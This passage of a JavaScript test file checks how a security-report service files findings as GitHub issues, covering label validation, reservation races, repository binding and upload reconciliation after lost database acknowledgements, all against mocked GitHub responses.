    return jsonResponse({}, 503)
  })
  await posting.promise
  assert.deepEqual(await createGithubIssue(second, { title: 'Twice', body: '' }, noFetch), { mode: 'pending', repositoryUrl: 'https://github.com/o/r/issues' })
  response.resolve(jsonResponse({ number: 73 }, 201))
  assert.equal((await winner).url, 'https://github.com/o/r/issues/73')
})

test('a lost issue reservation still returns a listing after the winner releases a rejected creation', async t => {
  const { db, prepare } = await issueFixture(t)
  const first = await prepare(installed()), second = await prepare(installed())
  const posting = Promise.withResolvers(), response = Promise.withResolvers()
  const winner = createGithubIssue(first, { title: 'Rejected', body: '' }, () => { posting.resolve(); return response.promise })
  const rejected = assert.rejects(winner, /github-issue-forbidden/u)
  await posting.promise
  const claim = db.claimManagedIssue.bind(db)
  t.mock.method(db, 'claimManagedIssue', async input => {
    const claimed = await claim(input)
    assert.equal(claimed, false)
    response.resolve(jsonResponse({}, 403))
    await rejected
    return claimed
  })
  const result = await createGithubIssue(second, { title: 'Race', body: '' }, noFetch)
  assert.equal(await db.getManagedIssue('own'), null)
  assert.deepEqual(result, { mode: 'pending', repositoryUrl: 'https://github.com/o/r/issues' })
})

for (const change of ['membership', 'report', 'session', 'permissions']) {
  test(`saved issue creation withholds details when ${change} changes during the external write`, async t => {
    const { db, blue, session, reportId, lookup, create } = await issueFixture(t)
    const url = 'https://github.com/o/r/issues/74'
    let writes = 0
    t.mock.method(globalThis, 'fetch', installed(async (asked, init) => {
      if (asked.includes('/labels/')) return jsonResponse({})
      if (init.method === 'POST') {
        writes++
        if (change === 'membership') await db.removeTeamMember(blue, session.userId)
        if (change === 'session') await db.deleteSession(session.id)
        return jsonResponse({ number: 74 }, 201)
      }
      assert.ok(asked.endsWith('/issues/74'))
      if (change === 'report') await db.setReportVisible(reportId, false)
      if (change === 'permissions') await db.setTeamMember(blue, session.userId, seesAll)
      return jsonResponse({ title: 'Withheld title', body: 'Withheld body', number: 74 })
    }))
    assert.deepEqual(await create({ title: 'Create once', body: '' }), { status: 201, body: { mode: 'created-unavailable' } })
    assert.equal((await db.getManagedIssue('own')).issueUrl, url)
    if (change !== 'session') {
      await db.setReportVisible(reportId, true)
      await db.setTeamMember(blue, session.userId, seesSecurity)
      assert.equal((await lookup()).body.url, url)
    }
    assert.equal(writes, 1)
  })
}

for (const available of [[], ['deepview'], ['security'], ['triage / qa?'], ['deepview', 'security', 'triage / qa?']]) {
  test(`issue API creates with only existing optional labels: ${available.join(', ') || '(none)'}`, async t => {
    const { db, cfg, lookup, create } = await issueFixture(t)
    cfg.githubNewIssueLabels = 'triage / qa?, missing label, SECURITY, deepview, triage / qa?'
    const requested = ['deepview', 'security', 'triage / qa?', 'missing label']
    const labelReads = [], writes = []
    t.mock.method(globalThis, 'fetch', installed((url, init) => {
      assert.equal(init.headers.authorization, 'Bearer acting-user-token')
      if (init.method === 'GET' && url.includes('/labels/')) {
        const name = labelOf(url)
        assert.equal(url, `https://api.github.com/repos/o/r/labels/${encodeURIComponent(name)}`, 'label names stay in one encoded path segment')
        labelReads.push(name)
        return available.includes(name) ? jsonResponse({ name }) : jsonResponse({}, 404)
      }
      if (url.endsWith('/issues/88')) return jsonResponse({ number: 88 })
      assert.equal(init.method, 'POST')
      assert.equal(url, 'https://api.github.com/repos/o/r/issues', 'no label-creation side effects')
      writes.push(JSON.parse(init.body))
      return jsonResponse({ number: 88 }, 201)
    }))
    assert.deepEqual(await lookup({ findingId: 'sec' }), { status: 200, body: { mode: 'api', labels: available } })
    assert.deepEqual(labelReads, requested, 'check every distinct requested name')
    const draft = { title: 'Security finding', body: 'Description' }
    assert.equal((await create({ findingId: 'sec', ...draft })).status, 201)
    assert.deepEqual(writes, [{ ...draft, labels: available }])
    assert.deepEqual(labelReads, [...requested, ...requested], 'POST revalidates labels instead of trusting the preview')
    assert.equal((await db.getManagedIssue('sec')).issueUrl, 'https://github.com/o/r/issues/88')
  })
}

// GitHub where nothing is written, its label `deepview` and those `found`
// by their name, as it spells them; `reads` gets the names asked for but that.
const labelled = (reads, found) => installed((url, init) => {
  assert.equal(init.method, 'GET')
  const name = labelOf(url)
  if (name === 'deepview') return jsonResponse({ name })
  reads.push(name)
  const label = found(name)
  return label ? jsonResponse({ name: label }) : jsonResponse({}, 404)
})
const advisoryUrl = 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc'

for (const [available, labels, reads] of [
  [[], [], ['dependencies', 'deps']],
  [['deps'], ['deps'], ['dependencies', 'deps']],
  [['dependencies'], ['dependencies'], ['dependencies']],
  [['dependencies', 'deps'], ['dependencies'], ['dependencies']],
]) {
  test(`an issue on an advisory takes dependencies, else deps: ${available.join(', ') || '(neither)'}`, async t => {
    const { cfg, prepare, holding } = await issueFixture(t)
    cfg.githubNewIssueLabels = ''
    await holding({ findings: [{ id: 'advised', advisory: { url: advisoryUrl, package: 'x' } }, { id: 'unlinked', advisory: { package: 'x' } }] })
    const labelReads = []
    const github = labelled(labelReads, name => available.find(label => label === name))
    const prepared = await prepare(github, { findingId: 'advised' })
    assert.equal(prepared.mode, 'api')
    assert.deepEqual(prepared.labels, ['deepview', ...labels])
    assert.deepEqual(labelReads, reads, 'deps is read only where dependencies is missing')
    // The form is handed both, GitHub setting those the repository has.
    assert.deepEqual((await prepare(noFetch, { findingId: 'advised' }, { config })).labels, ['deepview', 'dependencies', 'deps'])
    labelReads.length = 0
    assert.deepEqual((await prepare(github, { findingId: 'unlinked' })).labels, ['deepview'], 'an advisory without a link is no dependency issue')
    assert.deepEqual(labelReads, [])
  })
}

for (const [available, labels] of [[[], []], [['dos'], ['dos']], [['DoS'], ['DoS']], [['DOS'], ['DOS']]]) {
  test(`an issue on a finding of denial of service alone takes the repository's DoS label as it spells it: ${available.join(', ') || '(none)'}`, async t => {
    const { cfg, prepare, holding } = await issueFixture(t)
    cfg.githubNewIssueLabels = ''
    await holding({ findings: [{ id: 'dos', file: 'src/a.js', dosOnly: true }, { id: 'not', file: 'src/a.js', dosOnly: false }, { id: 'unstamped', file: 'src/a.js' }] })
    const labelReads = []
    // As GitHub, whatever the case asked for.
    const github = labelled(labelReads, name => available.find(label => label.toLowerCase() === name.toLowerCase()))
    const prepared = await prepare(github, { findingId: 'dos' })
    assert.equal(prepared.mode, 'api')
    assert.deepEqual(prepared.labels, ['deepview', ...labels])
    assert.deepEqual(labelReads, ['DoS'])
    const writes = []
    await createGithubIssue(prepared, { title: 'Stalls', body: '' }, (url, init) => {
      if (init.method === 'POST') writes.push(JSON.parse(init.body).labels)
      return jsonResponse({ number: 5 }, init.method === 'POST' ? 201 : 200)
    })
    assert.deepEqual(writes, [['deepview', ...labels]])
    assert.deepEqual((await prepare(noFetch, { findingId: 'dos' }, { config })).labels, ['deepview', 'DoS'])
    for (const findingId of ['not', 'unstamped']) {
      labelReads.length = 0
      assert.deepEqual((await prepare(github, { findingId })).labels, ['deepview'], findingId)
      assert.deepEqual(labelReads, [], findingId)
    }
  })
}

test('a configured dependencies label is asked for apart from the advisory choice, each name read once', async t => {
  const { cfg, prepare, holding } = await issueFixture(t)
  await holding({ findings: [{ id: 'advised', advisory: { url: advisoryUrl } }] })
  for (const [configured, available, labels, reads] of [
    ['deps', ['dependencies', 'deps'], ['dependencies', 'deps'], ['dependencies', 'deps']],
    ['deps', ['deps'], ['deps'], ['dependencies', 'deps']],
    ['deps', [], [], ['dependencies', 'deps']],
    ['Dependencies', ['dependencies', 'deps'], ['dependencies'], ['dependencies']],
    ['Dependencies', ['deps'], ['deps'], ['dependencies', 'deps']],
  ]) {
    cfg.githubNewIssueLabels = configured
    const labelReads = [], why = `${configured} with ${available.join(', ') || 'neither'}`
    const prepared = await prepare(installed(url => {
      const name = labelOf(url)
      if (name === 'deepview') return jsonResponse({}, 404)
      labelReads.push(name)
      return available.includes(name.toLowerCase()) ? jsonResponse({ name }) : jsonResponse({}, 404)
    }), { findingId: 'advised' })
    assert.deepEqual(prepared.labels, labels, why)
    assert.deepEqual(labelReads, reads, why)
  }
})

for (const [labels, applied] of [
  [undefined, ['deepview', 'security', 'custom']],
  [['custom', 'deepview'], ['deepview', 'custom']],
  [['security', 'not-proposed', 'Custom'], ['security']],
  [[], []],
]) {
  test(`issue creation sets only the proposed labels kept checked: ${JSON.stringify(labels)}`, async t => {
    const { cfg, prepare } = await issueFixture(t)
    cfg.githubNewIssueLabels = 'custom'
    const writes = []
    const github = installed((url, init) => {
      if (init.method === 'GET') return url.includes('/labels/') ? jsonResponse({}) : jsonResponse({}, 404)
      writes.push(JSON.parse(init.body))
      return jsonResponse({ number: 41 }, 201)
    })
    const prepared = await prepare(github, { findingId: 'sec' })
    assert.deepEqual(prepared.labels, ['deepview', 'security', 'custom'])
    const created = await createGithubIssue(prepared, { title: 'Title', body: 'Body', ...(labels ? { labels } : {}) }, github)
    assert.deepEqual(writes, [{ title: 'Title', body: 'Body', labels: applied }], 'never a label not proposed, so none is created')
    assert.deepEqual(created.issue.labels, applied)
  })
}

test('issue creation rejects malformed labels before any claim or write', async t => {
  const { db, prepare } = await issueFixture(t)
  const github = installed((url, init) => {
    assert.equal(init.method, 'GET', 'no issue is written')
    return jsonResponse({})
  })
  const prepared = await prepare(github, { findingId: 'sec' })
  for (const labels of ['deepview', null, [1], [['deepview']], Array.from({ length: 101 }, () => 'deepview')]) {
    await assert.rejects(createGithubIssue(prepared, { title: 'Title', body: 'Body', labels }, github), /bad-issue/u, JSON.stringify(labels).slice(0, 40))
  }
  assert.equal(await db.getManagedIssue('sec'), null)
})

for (const status of [401, 403, 429, 503]) {
  test(`optional label lookup preserves ${status} failures instead of treating them as missing`, async t => {
    const { db, prepare } = await issueFixture(t)
    const prepared = prepare(installed((url, init) => {
      assert.equal(init.method, 'GET', 'label validation cannot create an issue')
      if (url.endsWith('/labels/deepview')) return jsonResponse({ name: 'deepview' })
      assert.ok(url.endsWith('/labels/security'))
      return jsonResponse({}, status)
    }), { findingId: 'sec' })
    if (status === 401) assert.equal((await prepared).mode, 'authorize')
    else await assert.rejects(prepared, /github-unavailable/u)
    assert.equal(await db.getManagedIssue('sec'), null)
  })
}

// GitHub giving a new issue of the repository at `base` its `number`, and nothing said of any other.
const issuesOf = (base, number, seen = []) => (url, init) => {
  seen.push(url)
  assert.ok(url.startsWith(`https://api.github.com/repos/${base}/`), url)
  return installed(() => (init.method === 'POST' ? jsonResponse({ number }, 201) : jsonResponse({})))(url, init)
}

test('issue targets are bound to the finding/report rather than any repository in the team', async t => {
  const { db, blue, lookup, create, holding } = await issueFixture(t)
  await db.setTeamRepo(blue, 8, null)
  // The managed assignment remains o/r despite client-like fallback fields and
  // an embedded report header naming another repository in the same team.
  await holding({ repo: { github: 'o/other' }, findings: [{ id: 'own', file: 'src/a.js', _repoFallback: 'o/other' }] })
  const targets = []
  t.mock.method(globalThis, 'fetch', issuesOf('o/r', 95, targets))
  const repository = 'o/other'
  for (const response of [await lookup({ repository }), await create({ repository, title: 'Wrong repository', body: '' })]) {
    assert.deepEqual(response, { status: 400, body: { error: 'bad-issue-repository' } })
  }
  assert.deepEqual(targets, [], 'reject before installation, label, or issue API requests')
  assert.equal(await db.getManagedIssue('own'), null, 'forged target cannot reserve the global finding ID')
  const created = await create({ repository: 'O/R', title: 'Correct repository', body: '' })
  assert.deepEqual([created.status, created.body.url], [201, 'https://github.com/o/r/issues/95'])
  assert.equal((await db.getManagedIssue('own')).repoId, 7)
})

for (const linked of [false, true]) {
  test(`finding-specific upstream repository ${linked ? 'can create when linked to the team' : 'uses the form outside the team'}`, async t => {
    const { db, blue, prepare, holding } = await issueFixture(t)
    if (linked) await db.setTeamRepo(blue, 8, null)
    await holding({ findings: [{ id: 'own', file: 'node_modules/pkg/a.js', repo: { github: 'https://github.com/O/Other.git/tree/main' } }] })
    const calls = [], github = issuesOf('O/Other', 96, calls)
    await assert.rejects(prepare(github), /bad-issue-repository/u)
    const prepared = await prepare(github, { repository: 'o/other' })
    assert.equal(prepared.mode, linked ? 'api' : 'form')
    if (linked) {
      const result = await createGithubIssue(prepared, { title: 'Upstream finding', body: '' }, github)
      assert.equal(result.url, 'https://github.com/O/Other/issues/96')
      assert.equal((await db.getManagedIssue('own')).repoId, 8)
    } else {
      assert.deepEqual(calls, [])
      assert.equal(await db.getManagedIssue('own'), null)
    }
  })
}

// One on an advisory naming the advised package's repository as its own
// `repo`, which is no repository of the project's: it is filed in the
// report's (common/finding-repo.js).
test('a finding naming the advised package\'s repository is filed in the report\'s repository', async t => {
  const { prepare, holding } = await issueFixture(t)
  await holding({ findings: [
    { id: 'own', file: 'package.json', repo: { github: 'https://github.com/expressjs/body-parser.git' },
      package: { npm: { name: 'express', version: '4.18.0' } }, advisory: { package: 'body-parser', url: advisoryUrl } },
  ] })
  const github = issuesOf('o/r', 97)
  await assert.rejects(prepare(github, { repository: 'expressjs/body-parser' }), /bad-issue-repository/u)
  const prepared = await prepare(github)
  assert.equal(prepared.mode, 'api')
  const result = await createGithubIssue(prepared, { title: 'Advisory finding', body: '' }, github)
  assert.equal(result.url, 'https://github.com/o/r/issues/97')
})

test('an unsupported explicit finding repository cannot be replaced with the report assignment', async t => {
  const { db, prepare, holding } = await issueFixture(t)
  await holding({ findings: [{ id: 'own', file: 'src/a.js', repo: { github: 'https://gitlab.com/o/other' } }] })
  await assert.rejects(prepare(noFetch), /bad-issue-repository/u)
  assert.equal(await db.getManagedIssue('own'), null)
})

test('POST label preflight failures explicitly report no GitHub write and can be retried', async t => {
  const { db, create } = await issueFixture(t)
  const draft = { title: 'Retry preflight', body: '' }
  let labelsAvailable = false, writes = 0
  t.mock.method(globalThis, 'fetch', installed((url, init) => {
    if (url.includes('/labels/')) return jsonResponse({}, labelsAvailable ? 200 : 503)
    if (init.method === 'POST') { writes++; return jsonResponse({ number: 97 }, 201) }
    return jsonResponse({ number: 97 })
  }))
  assert.deepEqual(await create(draft), { status: 502, body: { error: 'github-unavailable' } })
  assert.equal(await db.getManagedIssue('own'), null)
  assert.equal(writes, 0)
  labelsAvailable = true
  const retried = await create(draft)
  assert.deepEqual([retried.status, retried.body.url], [201, 'https://github.com/o/r/issues/97'])
  assert.equal(writes, 1)
})

// The database done as asked by `method`, its answer lost.
function loseAnswer(t, db, method) {
  const done = db[method].bind(db)
  t.mock.method(db, method, async (...args) => { await done(...args); throw new Error('lost commit acknowledgement') })
}

// The database out of reach for an upload's `insert`, and for `resolve`, which
// would find whether it was made: checks both errors are warned of.
function loseDatabase(t, db, insert, resolve) {
  const errors = [new Error('connection lost'), new Error('still unavailable')]
  const warning = t.mock.method(console, 'warn', () => {})
  t.mock.method(db, insert, () => { throw errors[0] })
  t.mock.method(db, resolve, () => { throw errors[1] })
  return () => assert.deepEqual(warning.mock.calls.at(-1).arguments[1].errors, errors)
}

test('report upload reconciliation retains a committed file after acknowledgement loss', async t => {
  const { db, reportStore, asAdmin } = await managerContentFixture(t)
  const before = reportStore.map.size
  loseAnswer(t, db, 'insertOrReuseReport')
  const { status, body } = await asAdmin('/api/admin/reports', { body: '{"findings":[]}' })
  assert.equal(status, 201)
  assert.equal((await reportStore.get(body.id)).toString(), '{"findings":[]}')
  assert.equal(reportStore.map.size, before + 1)
})

test('uncertain report upload retains bytes while database reconciliation is unavailable', async t => {
  const { db, reportStore, asAdmin } = await managerContentFixture(t)
  const before = reportStore.map.size
  const checkWarning = loseDatabase(t, db, 'insertOrReuseReport', 'resolveReportUpload')
  assert.equal((await asAdmin('/api/admin/reports', { body: '{"findings":[]}' })).status, 500)
  assert.equal(reportStore.map.size, before + 1)
  checkWarning()
})

test('bundle upload reconciliation retains a committed file after acknowledgement loss', async t => {
  const maps = fakeBlobStore()
  const { db, asAdmin } = await managerContentFixture(t, { bundleStore: createBundleStore(fakeBlobStore(), maps) })
  loseAnswer(t, db, 'insertBundle')
  const { status, body } = await asAdmin('/api/admin/bundles', { body: sourcemap, headers: { 'x-bundle-filename': 'source.map', ...at(7) } })
  assert.deepEqual([status, body.byteSize, body.deduped], [201, sourcemap.length, undefined])
  assert.ok(await db.getBundle(body.id))
  assert.ok(await maps.get(body.id), 'the committed file must not be deleted as a failed candidate')
})

test('uncertain bundle upload preserves bytes and both errors if reconciliation fails', async t => {
  const archive = fakeBlobStore()
  const { db, asAdmin } = await managerContentFixture(t, { bundleStore: createBundleStore(archive, fakeBlobStore()) })
  const checkWarning = loseDatabase(t, db, 'insertBundle', 'resolveBundleUpload')
  assert.equal((await asAdmin('/api/admin/bundles', { body: 'private bundle bytes', headers: { 'x-bundle-filename': 'source.stasis.code.br', ...at(7) } })).status, 500)
  assert.equal(archive.map.size, 1)
  checkWarning()
})
